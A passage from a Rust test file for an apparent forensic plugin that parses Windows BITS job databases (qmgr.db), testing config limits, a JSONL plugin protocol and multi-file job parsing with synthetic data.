    assert!(matches!(err, PluginError::Cancelled));
}

#[test]
fn enforces_input_size_limit_and_strict_config() {
    assert!(ParseConfig::from_json(&json!({})).is_ok());
    assert!(ParseConfig::from_json(&json!({"unknownKey": 1})).is_err());
    assert!(ParseConfig::from_json(&json!({"maxInputBytes": 0})).is_err());

    let dir = TempDir::new().unwrap();
    let db_path = dir.path().join("qmgr.db");
    std::fs::write(&db_path, build_synthetic_qmgr_ese(4096)).unwrap();

    let config = ParseConfig::from_json(&json!({"maxInputBytes": 128})).unwrap();
    let mut sink = CollectingSink::default();
    let err = parse_input(
        &make_input(&db_path, "qmgr.db"),
        config,
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap_err();
    assert!(matches!(err, PluginError::InputTooLarge { .. }));
}

#[test]
fn end_to_end_jsonl_protocol_workflow() {
    use std::io::{BufRead, BufReader};

    let dir = TempDir::new().unwrap();
    let db_path = dir.path().join("qmgr.db");
    std::fs::write(&db_path, build_synthetic_qmgr_ese(4096)).unwrap();

    let bin = env!("CARGO_BIN_EXE_martyrdom-windows-bits");
    let mut child = Command::new(bin)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("failed to spawn martyrdom-windows-bits");

    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());

    let mut read_frame = || -> Value {
        let mut line = String::new();
        let n = stdout.read_line(&mut line).unwrap();
        assert!(n > 0, "unexpected EOF on plugin stdout");
        serde_json::from_str(&line).unwrap()
    };

    // 1. Input before start -> error
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "input",
            "input_id": "pre-start",
            "staged_path": db_path
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let f = read_frame();
    assert_eq!(f["type"], "error");
    assert_eq!(f["input_id"], "pre-start");

    // 2. Unsupported protocol -> error
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "start",
            "protocol": "martyrdom.plugin/v999",
            "run_id": "run-bad"
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let f = read_frame();
    assert_eq!(f["type"], "error");
    assert_eq!(f["code"], "PROTOCOL_ERROR");

    // 3. Valid start -> ready
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "start",
            "protocol": "martyrdom.plugin/v1",
            "run_id": "run-1",
            "config": {}
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let f = read_frame();
    assert_eq!(f["type"], "ready");

    // 4. Valid input -> read frames interactively until `complete`
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "input",
            "input_id": "inp-ese-1",
            "object_id": "obj-42",
            "staged_path": db_path,
            "metadata": {
                "source_path": "ProgramData/Microsoft/Network/Downloader/qmgr.db"
            }
        })
    )
    .unwrap();
    stdin.flush().unwrap();

    let mut emitted_artifacts = Vec::new();
    loop {
        let f = read_frame();
        match f.get("type").and_then(Value::as_str) {
            Some("artifact") => emitted_artifacts.push(f),
            Some("complete") => {
                assert_eq!(f["input_id"], "inp-ese-1");
                assert_eq!(f["stats"]["artifacts"], 2);
                assert_eq!(f["stats"]["persistence_jobs"], 1);
                break;
            }
            Some("progress") => {}
            other => panic!("unexpected frame during inp-ese-1: {other:?} ({f})"),
        }
    }
    assert_eq!(emitted_artifacts.len(), 2);

    let job1_guid = format_guid(&[
        0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff,
        0x01,
    ]);
    assert!(emitted_artifacts.iter().any(|f| {
        f["artifact"]["type"] == ARTIFACT_TYPE_BITS_JOB
            && f["artifact"]["attributes"]["job_id"] == job1_guid
            && f["artifact"]["attributes"]["has_persistence_command"] == true
    }));

    // 5. Cancel followed by input -> CANCELLED error + complete(cancelled=true)
    writeln!(stdin, "{}", json!({"type": "cancel"})).unwrap();
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "input",
            "input_id": "inp-cancelled",
            "staged_path": db_path
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let err_frame = read_frame();
    assert_eq!(err_frame["type"], "error");
    assert_eq!(err_frame["input_id"], "inp-cancelled");
    assert_eq!(err_frame["code"], "CANCELLED");
    let complete_err = read_frame();
    assert_eq!(complete_err["type"], "complete");
    assert_eq!(complete_err["input_id"], "inp-cancelled");
    assert_eq!(complete_err["stats"]["cancelled"], true);

    // 6. Finish
    writeln!(stdin, "{}", json!({"type": "finish"})).unwrap();
    drop(stdin);

    let status = child.wait().unwrap();
    assert!(status.success());
}

#[test]
fn handles_multi_file_job_and_url_first_ordering() {
    use martyrdom_windows_bits::bits::parse_files_blob;

    // Two files in one blob: one with standard (local_path, remote_url) and one with (remote_url, local_path).
    let blob = build_files_blob(
        &[
            SyntheticFileSpec {
                local_path: r"C:\Users\alice\Downloads\a.bin",
                remote_url: "https://files.example/a.bin",
                tmp_path: r"C:\Users\alice\Downloads\BIT1.tmp",
                bytes_total: 1000,
                bytes_transferred: 1000,
                volume_guid: None,
            },
            SyntheticFileSpec {
                local_path: "https://files.example/b.bin",
                remote_url: r"C:\Users\alice\Downloads\b.bin",
                tmp_path: r"C:\Users\alice\Downloads\BIT2.tmp",
                bytes_total: 2500,
                bytes_transferred: 500,
                volume_guid: None,
            },
        ],
        true,
    );

    let parsed = parse_files_blob(&blob, 64 * 1024);
    assert_eq!(parsed.len(), 2);
    assert_eq!(
        parsed[0].remote_url.as_deref(),
        Some("https://files.example/a.bin")
    );
    assert_eq!(
        parsed[0].local_path.as_deref(),
        Some(r"C:\Users\alice\Downloads\a.bin")
    );
    assert_eq!(
        parsed[1].remote_url.as_deref(),
        Some("https://files.example/b.bin")
    );
    assert_eq!(
        parsed[1].local_path.as_deref(),
        Some(r"C:\Users\alice\Downloads\b.bin")
    );
    assert_eq!(parsed[0].bytes_total, Some(1000));
    assert_eq!(parsed[1].bytes_transferred, 500);
}

